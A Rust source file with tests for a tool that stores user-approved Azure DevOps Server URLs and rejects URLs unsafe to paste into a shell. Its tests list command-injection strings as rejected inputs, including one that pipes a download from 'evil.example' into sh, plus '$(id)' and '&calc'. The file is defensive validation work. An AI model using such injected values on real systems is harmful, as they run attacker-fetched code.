use std::{
    fmt,
    fs::{self, File},
    io::{self, Write},
    path::{Path, PathBuf},
};

use atomic_write_file::AtomicWriteFile;
use easy_ext::ext;
use serde::{Deserialize, Serialize};
use thiserror::Error;
use url::{Host, Url};

use crate::{
    domain::tracker::{Collection, CollectionError},
    folders::PathExt as _,
};

/// The comment `tj items allow` writes above the list.
const HEADER: &str = "# Azure DevOps Server collections approved to receive your Azure credential.\n\
                      # `tj items allow URL` adds one.\n";

/// An Azure DevOps Server collection a user can approve to receive their Azure credential: https,
/// or http on a loopback address. A repository chooses the URL and TJ prints it, quoted, in a
/// command to paste, so it has only letters, digits, `-._~:/[]` and at most one %-escape. Inside
/// double quotes no POSIX shell or PowerShell gives those characters a meaning, and cmd, which
/// expands `%NAME%` even there, needs two `%`.
#[derive(Debug, Clone, PartialEq, Eq, Hash)]
pub struct Server(Collection);

/// The URL cannot name an approvable server.
#[derive(Debug, Error, PartialEq, Eq)]
pub enum ParseError {
    /// The URL is not a collection's base address.
    #[error("`{url}` is not an Azure DevOps collection URL")]
    Url {
        /// The rejected URL.
        url: String,
        /// Why.
        #[source]
        source: CollectionError,
    },
    /// The collection cannot be approved.
    #[error(transparent)]
    Unapprovable(Unapprovable),
}

/// A collection cannot be approved to receive the credential.
#[derive(Debug, Error, PartialEq, Eq)]
pub enum Unapprovable {
    /// The URL would send the credential unencrypted.
    #[error("`{0}` must use https (http is accepted only for localhost)")]
    Insecure(String),
    /// The URL has characters a shell could read differently.
    #[error(
        "`{0}` cannot be approved: its URL may contain only letters, digits, `-._~:/[]` and one %-escape"
    )]
    Characters(String),
}

/// Where a URL points.
#[ext(UrlExt)]
impl Url {
    /// Whether the host is this machine, where http cannot expose a credential.
    fn has_loopback_host(&self) -> bool {
        match self.host() {
            Some(Host::Domain(name)) => name.eq_ignore_ascii_case("localhost"),
            Some(Host::Ipv4(address)) => address.is_loopback(),
            Some(Host::Ipv6(address)) => address.is_loopback(),
            None => false,
        }
    }
}

impl Server {
    /// The server at the collection URL `url`, compared and written after the same normalisation
    /// as a project's selection.
    pub fn parse(url: &str) -> Result<Self, ParseError> {
        let collection = Collection::parse(url).map_err(|source| ParseError::Url {
            url: url.to_owned(),
            source,
        })?;
        Self::new(collection).map_err(ParseError::Unapprovable)
    }

    pub(super) fn new(collection: Collection) -> Result<Self, Unapprovable> {
        let url = collection.url();
        if url.scheme() == "http" && !url.has_loopback_host() {
            return Err(Unapprovable::Insecure(url.to_string()));
        }
        let mut escapes = 0;
        let mut characters = url.as_str().chars();
        while let Some(character) = characters.next() {
            let plain = if character == '%' {
                escapes += 1;
                escapes == 1
                    && characters.next().is_some_and(|c| c.is_ascii_hexdigit())
                    && characters.next().is_some_and(|c| c.is_ascii_hexdigit())
            } else {
                character.is_ascii_alphanumeric() || "-._~:/[]".contains(character)
            };
            if !plain {
                return Err(Unapprovable::Characters(url.to_string()));
            }
        }
        Ok(Self(collection))
    }

    /// The URL, as compared and written.
    pub fn url(&self) -> &str {
        self.0.url().as_str()
    }

    pub(super) fn into_collection(self) -> Collection {
        self.0
    }
}

impl fmt::Display for Server {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str(self.url())
    }
}

/// The servers a user approved, kept in `azure.toml` in their TJ configuration folder. A project's
/// selection names its server, but only these approvals, which a repository cannot supply, let the
/// credential go anywhere other than Azure DevOps Services.
#[derive(Debug, Clone, PartialEq, Eq, Hash)]
pub struct Approvals {
    file: PathBuf,
}

/// `azure.toml` as written, its servers unchecked until read.
#[derive(Deserialize, Serialize)]
#[serde(deny_unknown_fields)]
struct Saved {
    #[serde(default)]
    servers: Vec<String>,
}

/// The approved servers could not be read.
#[derive(Debug, Error)]
pub enum ReadError {
    /// The file exists but could not be read.
    #[error("could not read {}", .file.display())]
    Unreadable {
        /// The approvals file, `azure.toml` in TJ's configuration folder.
        file: PathBuf,
        /// Why.
        #[source]
        source: io::Error,
    },
    /// The file is not a TOML list of servers.
    #[error("{} is not a list of approved servers", .file.display())]
    Syntax {
        /// The approvals file, `azure.toml` in TJ's configuration folder.
        file: PathBuf,
        /// Why.
        #[source]
        source: toml::de::Error,
    },
    /// The file lists a URL that cannot be approved.
    #[error("{} lists a server that cannot be approved", .file.display())]
    Server {
        /// The approvals file, `azure.toml` in TJ's configuration folder.
        file: PathBuf,
        /// Why.
        #[source]
        source: ParseError,
    },
}

/// A server could not be approved.
#[derive(Debug, Error)]
pub enum ApproveError {
    /// The current approvals could not be read, so they are left unchanged.
    #[error(transparent)]
    Read(#[from] ReadError),
    /// Another approval's lock could not be waited for.
    #[error("could not lock {}", .file.display())]
    Lock {
        /// The lock file.
        file: PathBuf,
        /// Why.
        #[source]
        source: io::Error,
    },
    /// The approvals could not be saved.
    #[error("could not write {}", .file.display())]
    Write {
        /// The approvals file, `azure.toml` in TJ's configuration folder.
        file: PathBuf,
        /// Why.
        #[source]
        source: io::Error,
    },
}

impl Approvals {
    /// The approvals kept in the TJ configuration folder `config`.
    pub fn new(config: &Path) -> Self {
        Self {
            file: config.join("azure.toml"),
        }
    }

    /// The file holding them.
    pub fn file(&self) -> &Path {
        &self.file
    }

    /// The approved servers; none before the first approval.
    pub fn servers(&self) -> Result<Vec<Server>, ReadError> {
        let text = match fs::read_to_string(&self.file) {
            Ok(text) => text,
            Err(error) if error.kind() == io::ErrorKind::NotFound => return Ok(Vec::new()),
            Err(source) => {
                return Err(ReadError::Unreadable {
                    file: self.file.clone(),
                    source,
                });
            }
        };
        let saved: Saved = toml::from_str(&text).map_err(|source| ReadError::Syntax {
            file: self.file.clone(),
            source,
        })?;
        let mut servers: Vec<Server> = Vec::new();
        for url in saved.servers {
            let server = Server::parse(&url).map_err(|source| ReadError::Server {
                file: self.file.clone(),
                source,
            })?;
            if !servers.contains(&server) {
                servers.push(server);
            }
        }
        Ok(servers)
    }

    /// Approve `server`. Approvals made at the same time wait for each other, and a reader sees
    /// the list before or after an approval, never part of one.
    pub fn approve(&self, server: &Server) -> Result<(), ApproveError> {
        let unwritten = |source| ApproveError::Write {
            file: self.file.clone(),
            source,
        };
        if let Some(folder) = self.file.parent() {
            folder.create_private().map_err(unwritten)?;
        }
        let lock = self.file.with_extension("lock");
        let _held = File::options()
            .create(true)
            .truncate(false)
            .write(true)
            .open(&lock)
            .and_then(|held| held.lock().map(|()| held))
            .map_err(|source| ApproveError::Lock {
                file: lock.clone(),
                source,
            })?;
        let mut servers = self.servers()?;
        if servers.contains(server) {
            return Ok(());
        }
        servers.push(server.clone());
        let saved = Saved {
            servers: servers.iter().map(|known| known.url().to_owned()).collect(),
        };
        let list = toml::to_string_pretty(&saved).expect("a list of URLs is valid TOML");
        let mut file = AtomicWriteFile::open(&self.file).map_err(unwritten)?;
        file.write_all(format!("{HEADER}{list}").as_bytes())
            .map_err(unwritten)?;
        file.commit().map_err(unwritten)
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn a_server_is_https_or_loopback_http_named_only_by_plain_characters() {
        let parsed = |url: &str| Server::parse(url).map(|server| server.to_string());
        for (url, normalised) in [
            (
                "https://boards.example:8443/tfs/A/",
                "https://boards.example:8443/tfs/A",
            ),
            ("http://127.0.0.1:9/a", "http://127.0.0.1:9/a"),
            ("http://[::1]:9/a%20b", "http://[::1]:9/a%20b"),
        ] {
            assert_eq!(parsed(url).as_deref(), Ok(normalised));
        }
        assert_eq!(
            parsed("http://boards.example/tfs/A"),
            Err(ParseError::Unapprovable(Unapprovable::Insecure(
                "http://boards.example/tfs/A".to_owned()
            )))
        );
        assert!(matches!(parsed("boards"), Err(ParseError::Url { .. })));
        // A URL a shell would read differently is never offered as a command to run.
        for hostile in [
            "https://x.example/a;curl$IFS'evil.example/x'|sh",
            "https://x.example/a&calc",
            "https://x.example/$(id)",
            "https://x.example/a%zz",
            // cmd expands `%CD%` even inside quotes.
            "https://x.example/%CD%41",
            "https://x.example/a%20b%20c",
        ] {
            assert!(
                matches!(
                    parsed(hostile),
                    Err(ParseError::Unapprovable(Unapprovable::Characters(_)))
                ),
                "{hostile}"
            );
        }
    }

    #[test]
    fn approved_servers_are_kept_once_and_read_back() {
        let folder = tempfile::tempdir().expect("a temporary folder");
        let approvals = Approvals::new(&folder.path().join("tjentic"));
        assert_eq!(approvals.servers().expect("no file yet"), []);
        let server = |url: &str| Server::parse(url).expect("an approvable server");
        for url in [
            "https://boards.example:8443/tfs/A/",
            "https://boards.example:8443/tfs/A",
            "http://127.0.0.1:9/a",
        ] {
            approvals.approve(&server(url)).expect("approved");
        }
        let expected = [
            server("https://boards.example:8443/tfs/A"),
            server("http://127.0.0.1:9/a"),
        ];
        assert_eq!(approvals.servers().expect("readable"), expected);
        let written = fs::read_to_string(approvals.file()).expect("written");
        assert!(written.starts_with(HEADER), "{written}");
        assert_eq!(
            toml::from_str::<Saved>(&written).expect("TOML").servers,
            expected.map(|server| server.url().to_owned())
        );
        let unreadable = |text: &str| {
            fs::write(approvals.file(), text).expect("written");
            approvals.servers()
        };
        assert!(matches!(
            unreadable("servers = [\"http://boards.example/x\"]\n"),
            Err(ReadError::Server { .. })
        ));
        assert!(matches!(
            unreadable("server = []\n"),
            Err(ReadError::Syntax { .. })
        ));
        // A list TJ cannot read is never rewritten, so nothing the user wrote is lost.
        assert!(matches!(
            approvals.approve(&server("https://boards.example/tfs/B")),
            Err(ApproveError::Read(_))
        ));
        assert_eq!(
            fs::read_to_string(approvals.file()).expect("kept"),
            "server = []\n"
        );
    }

    #[test]
    fn approvals_made_at_the_same_time_are_all_kept() {
        let folder = tempfile::tempdir().expect("a temporary folder");
        let approvals = Approvals::new(folder.path());
        let servers: Vec<_> = (0..24)
            .map(|index| {
                Server::parse(&format!("https://boards.example/tfs/C{index}"))
                    .expect("an approvable server")
            })
            .collect();
        std::thread::scope(|scope| {
            for server in &servers {
                let approvals = &approvals;
                scope.spawn(move || approvals.approve(server).expect("approved"));
            }
        });
        let mut kept = approvals.servers().expect("readable");
        kept.sort_by(|a, b| a.url().cmp(b.url()));
        let mut expected = servers.clone();
        expected.sort_by(|a, b| a.url().cmp(b.url()));
        assert_eq!(kept, expected);
    }
}
